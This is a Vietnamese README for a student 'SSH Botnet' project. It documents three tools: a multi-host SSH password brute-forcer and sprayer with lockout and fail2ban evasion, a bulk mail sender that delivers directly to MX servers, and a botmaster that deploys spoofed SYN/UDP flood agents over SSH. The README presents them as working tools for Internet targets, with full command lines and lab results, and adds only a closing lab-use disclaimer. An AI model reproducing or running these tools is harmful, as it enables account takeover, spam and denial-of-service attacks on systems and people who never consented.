# SSH Botnet — 3 kịch bản (Nhóm 13)

Cài đặt thực hành cho báo cáo *"Tìm Hiểu Về SSH Botnet"*: ba chương trình Python
hoàn chỉnh, chạy được với target Internet, có đo lường hiệu quả thật.

| File | Kịch bản | Kỹ thuật |
|---|---|---|
| `k1_bruteforce_ssh.py` | Dò mật khẩu SSH | TCP → KEX → `auth_password` thật của paramiko, đa mục tiêu, đa luồng, rate limit, resume, key-auth |
| `k2_spam_smtp.py` | Gửi thư hàng loạt | `smtplib` + `EmailMessage`; 2 chế độ: relay có auth (STARTTLS/SMTPS) và **direct-to-MX** (tự phân tích bản ghi MX rồi giao thẳng cổng 25) |
| `k3_ssh_botnet.py` | BotMaster + bot + DDoS | Master SSH vào từng bot, đẩy agent, bot phát **SYN/UDP flood** bằng engine C biên dịch tại chỗ, ghi status JSON, master tổng hợp pps |

Khác bản trong báo cáo: cả ba đều là chương trình thật, không phải đoạn minh hoạ.
Ví dụ bản báo cáo dùng `itertools` để "đoán" một chuỗi hard-code — không liên quan
gì tới SSH; ở đây mỗi lần thử là một phiên SSH thật và được xác thực bằng `id -un`.

## Cài đặt

```bash
python3 -m pip install -r requirements.txt   # paramiko
```

Tuỳ chọn: `hping3` (engine dự phòng cho k3), `dig` (fallback phân tích MX cho k2),
`cc`/`gcc` trên bot (để build engine C — nhanh nhất).

## 1. `k1_bruteforce_ssh.py`

```bash
# 1 host, nhiều user, wordlist
python3 k1_bruteforce_ssh.py 203.0.113.10 -u root -u admin -P words.txt -t 32 --rate 20

# nhiều host, password spray (1 mật khẩu cho nhiều user — tránh lockout)
python3 k1_bruteforce_ssh.py --targets hosts.txt -U users.txt \
    --password 'Summer2026!' --mode spray -t 16 --host-parallel 8

# quét cả dải /24
python3 k1_bruteforce_ssh.py 203.0.113.0/24 -p 22 -u root -P words.txt \
    -t 24 --host-parallel 16 --report report.json

# thử private key
python3 k1_bruteforce_ssh.py 203.0.113.10 -U users.txt --key ~/.ssh/id_rsa
```

Điểm chính:

- 3 chế độ: `combo` (user × pass), `spray` (pass × user), `userpass` (mỗi user hết wordlist).
- `--rate` là rate limit **toàn cục**; `--delay` / `--jitter` làm nhịp không đều.
- Tự phát hiện host bắt đầu chặn (fail2ban/reset): 3 lỗi mạng liên tiếp → backoff
  luỹ thừa, `--dead-after` lỗi → bỏ host, đi tiếp host khác.
- Resume: đọc `ssh_hits.jsonl` cũ, bỏ qua cặp `host:user` đã có.
- Kết quả: `ssh_hits.jsonl` (JSON có evidence `id -un`), `ssh_hits.txt`
  (`user:pass@host:port`), `--report` ghi báo cáo tổng hợp từng host.
- Phân loại lỗi trong báo cáo cuối: `auth-failed`, `network:timeout`,
  `password-auth-disabled:[...]`, `not-ssh`, `blocked/rate-limited`…

Kết quả đo trong lab (sshd thật, 3 user, 101 mật khẩu):

```
[+] HIT 127.0.0.1:2222 bot1:BotLab!2026 (bot1)
[*] Hoan tat 1/1 host trong 11.9s | 101 lan thu (8.5/s) | 1 hit
[*] Loi: auth-failed=100
```

## 2. `k2_spam_smtp.py`

Hai chế độ.

**a) `relay`** — đăng nhập SMTP relay có xác thực (Gmail App Password, SES, Mailgun…):

```bash
python3 k2_spam_smtp.py --mode relay --host smtp.gmail.com --port 587 \
    --tls starttls --user me@gmail.com \
    --to-file list.csv --subject "Xin chao {name}" --body-file body.txt \
    --count 2 --workers 8 --rate 5
# mật khẩu: --password, hoặc env SMTP_PASSWORD, hoặc nhập ẩn
```

**b) `direct-mx`** — không cần relay, tự tìm MX của từng domain rồi giao thẳng cổng 25:

```bash
python3 k2_spam_smtp.py --mode direct-mx --from noreply@yourdomain.tld \
    --to-file list.csv --subject "Xin chao {name}" --body "Noi dung {index}" \
    --workers 8 --delay 1

# xem kế hoạch MX + sinh .eml, không gửi thật
python3 k2_spam_smtp.py --mode direct-mx --dry-run --from a@yourdomain.tld \
    --to x@gmail.com --to y@outlook.com --subject Hi --body Hello --save-dir out
```

Điểm chính: `{email} {name} {domain} {index}` trong subject/body; retry có backoff
cho 4xx, 5xx là permanent; cache kết nối theo domain/relay (`--max-per-conn`);
`--header`, `--reply-to`, `--unsubscribe`, `--html`; ghi `.eml` bằng `--dry-run`.

> **Thực tế khi test với Gmail:** `direct-mx` giao được tới `gmail-smtp-in`
> nhưng bị từ chối đúng luật —
> `550 5.7.26 … requires all senders to authenticate with either SPF or DKIM`
> (và `550 5.7.26 … domain's DMARC policy` nếu From là `example.com`).
> Muốn vào inbox Gmail/Outlook **phải dùng `relay` có xác thực** (App Password),
> hoặc domain gửi có SPF + DKIM + DMARC hợp lệ. Công cụ báo đúng mã lỗi và lý do.

Test nội bộ bằng sink SMTP (`tools/smtp_sink.py`, không auth, không TLS):

```bash
python3 tools/smtp_sink.py /tmp/mailbox 2525 &
python3 k2_spam_smtp.py --mode relay --host 127.0.0.1 --port 2525 --tls none \
    --from a@lab.local --to-file rcpts.csv --count 2 --workers 4
# -> sent=40 failed=0, sink nhận đủ 40 file .eml, subject đã cá nhân hoá
```

## 3. `k3_ssh_botnet.py`

```bash
cp bots.example.json bots.json     # sửa host/user/password
python3 k3_ssh_botnet.py --bots bots.json
```

Lệnh trong shell của master:

```
list                                  trang thai ket noi bot
ping [bot...]                         SSH + thong tin may (ip, kernel, cc, hping3)
sysinfo                               CPU/RAM/load
deploy [bot...]                       day agent + engine C, bien dich tai bot
attack <target[,t2,..]> <port> [duration=10] [pps=1000] [source=own|rand|IP] [flood=syn|udp]
status [bot...]                       doc status agent (sent / pps / elapsed)
stop [bot...]                         dung agent + hping3
exec <lenh...>                        chay lenh tren moi bot
```

Chạy không tương tác (dùng cho test tự động):

```bash
python3 k3_ssh_botnet.py --bots bots.json --monitor 5 \
  --run "ping" --run "deploy" \
  --run "attack 203.0.113.10,203.0.113.11 80 15 5000 rand" \
  --run "status" --run "stop"
```

Kiến trúc:

- Mỗi bot = 1 thread + 1 kênh SSH **bền vững** (keepalive 30 s), lệnh xếp hàng qua
  `queue`, tự nối lại khi đứt.
- `deploy` chỉ dùng **một** lệnh shell: `echo <base64> | base64 -d` cho agent Python
  và cho `syn.c`, sau đó `cc -O3` tại bot. Không cần SFTP, không cần apt.
- Agent chạy nền (`nohup`), ghi `/tmp/.k3_agent.status.json` (atomic rename) gồm
  `pid, sent, elapsed, running, engine, pps, flood`. Master đọc file này để tổng hợp.
- **3 engine**, agent tự chọn (`--engine auto`):
  - `c` — raw socket C, header đã tiền tính, pacing theo pps, đếm chính xác số gói.
  - `hping3` — `-S -p <port> -d 0 -i u<interval>` (+ `--rand-source` / `--spoof`);
    dùng `-i` để giới hạn pps thay vì `--flood` (không treo master).
  - `python` — raw socket thuần Python, fallback khi bot không có `cc` và `hping3`.
- Đa mục tiêu: bot thứ *i* nhận target thứ *i* (round-robin).
- `source`: `own` = IP thật của bot, `rand` = random mỗi gói (spoof), hoặc một IP cụ thể.

### Lab bằng Docker (thay VirtualBox)

`tools/docker_lab.sh` dựng 3 "bot" + 1 "victim", mỗi container một IP riêng —
tương đương 4 VM nhưng nhẹ hơn nhiều:

```bash
./tools/docker_lab.sh up      # ubuntu:24.04 + openssh-server + gcc + hping3 + tcpdump
python3 k3_ssh_botnet.py --bots bots.json      # bots.json = bots.example.json
./tools/docker_lab.sh down
```

Với VirtualBox: đặt 3 VM ở chế độ NAT Network (`192.168.56.101-103`), cài
`openssh-server` + `gcc`, rồi sửa `bots.json` tương ứng — định dạng file giống hệt.

### Kết quả đo thật trong lab

Test 1 — 3 bot, C engine, 5 000 pps/bot, 5 s, `--source rand`, victim bắt bằng tcpdump:

```
[*] Attack 172.30.0.100:80 flood=syn duration=5s pps/bot=5000 engine=c tren 3 bot
    pps=    15612 | tong sent=30750 | bot chay=3
    pps=    15443 | tong sent=46500 | bot chay=3
    pps=    15536 | tong sent=62250 | bot chay=3
  [bot1] sent=25000   [bot2] sent=25000   [bot3] sent=25000

victim tcpdump: 75000 goi SYN   (dung bang 3 x 25000, khong mat goi)
```

Test 2 — vòng đời start → status → stop (3 000 pps/bot, duration 60 s, dừng sau ~1,4 s):

```
status: bot1..3  RUN=True  ENGINE=c  SENT=3000  ELAPSED=1.0
stop  : [bot1] STOPPED [bot2] STOPPED [bot3] STOPPED
status: bot1..3  RUN=False ENGINE=c  SENT=4350  ELAPSED=1.41
```

Test 3 — engine dự phòng: `--engine python` 800 pps/bot chạy đúng 800 pps;
`--engine hping3 --flood udp` cổng 53 chạy đúng, victim bắt được gói UDP.

### Ghi chú vận hành

- Nếu bot là Ubuntu 22.04 trong Docker mà sshd log `ppoll: Invalid argument` liên
  tục (sshd 8.9 trên kernel WSL2) → dùng base image Ubuntu 24.04 (sshd 9.6) như
  `tools/docker_lab.sh`.
- `stop` dùng `pkill -f '[k]3_agent[.]py'` (bracket) để không tự kill shell đang chạy lệnh.
- Agent giới hạn `duration ≤ 86400`, `pps ≤ 1 000 000`, và từ chối target không
  phân giải được — tránh flood nhầm do lỗi gõ.

## Cấu trúc

```
k1_bruteforce_ssh.py     dò mật khẩu SSH đa mục tiêu
k2_spam_smtp.py          gửi thư: relay có auth / direct-to-MX
k3_ssh_botnet.py         BotMaster + agent SYN/UDP flood (3 engine)
words.txt                wordlist mẫu (102 mật khẩu phổ biến)
bots.example.json        mẫu cấu hình bot (Docker 172.30.0.x / VBox 192.168.56.x)
requirements.txt         paramiko
tools/smtp_sink.py       SMTP sink để test k2 (không auth, lưu .eml)
tools/docker_lab.sh      dựng/xoá lab 3 bot + 1 victim
```

## Miễn trừ

Chỉ dùng cho môi trường lab được phép: máy của bạn, VM/container của bạn, hoặc
target nằm trong scope uỷ quyền bằng văn bản. Brute-force SSH, gửi thư hàng loạt
và flood đều là hành vi bị pháp luật xử lý khi nhắm vào hệ thống không được phép.
`k2 --mode direct-mx` gửi thư không qua relay xác thực sẽ bị Gmail/Outlook chặn
(SPF/DKIM) và làm hỏng uy tín IP/domain của bạn.
